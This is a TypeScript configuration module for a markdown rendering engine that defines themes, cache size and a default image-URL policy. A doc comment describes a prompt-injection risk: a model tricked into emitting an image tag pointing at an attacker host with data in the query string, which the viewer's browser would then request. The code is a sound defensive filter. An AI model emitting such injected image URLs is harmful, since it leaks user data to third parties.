/**
 * Engine configuration and defaults.
 *
 * @module @spatial-markdown/engine
 */

import type { ThemeConfig } from './types/theme';
import { defaultTheme } from './types/theme';

/**
 * Decides which image URL (if any) the renderer may load for an `<Image>`.
 * Return the URL to load (possibly rewritten, e.g. through your own image
 * proxy) or `null` to drop the image.
 */
export type ImageSrcResolver = (src: string) => string | null;

export interface EngineConfig {
  readonly theme: ThemeConfig;
  readonly measurementCacheSize: number;
  /**
   * Image URL policy. Image URLs come straight from model output, so a
   * prompt-injected `<Image src="https://attacker/?data=...">` would make
   * the viewer's browser send a request. The default allows only `https:`,
   * `http:` and `data:image/...` URLs (plus relative URLs); supply your own
   * resolver to restrict hosts or route images through a proxy.
   */
  readonly resolveImageSrc: ImageSrcResolver;
}

/** Default image policy: web and inline-image URLs only. */
export const defaultImageSrcResolver: ImageSrcResolver = (src) => {
  const trimmed = src.trim();
  if (trimmed.length === 0) return null;
  if (/^data:image\//i.test(trimmed)) return trimmed;
  const scheme = /^([a-z][a-z0-9+.-]*):/i.exec(trimmed);
  if (scheme === null) return trimmed; // relative URL
  const name = scheme[1]!.toLowerCase();
  return name === 'https' || name === 'http' ? trimmed : null;
};

export const defaultConfig: EngineConfig = {
  theme: defaultTheme,
  measurementCacheSize: 2048,
  resolveImageSrc: defaultImageSrcResolver,
};

export function mergeConfig(partial: Partial<EngineConfig>): EngineConfig {
  return { ...defaultConfig, ...partial };
}
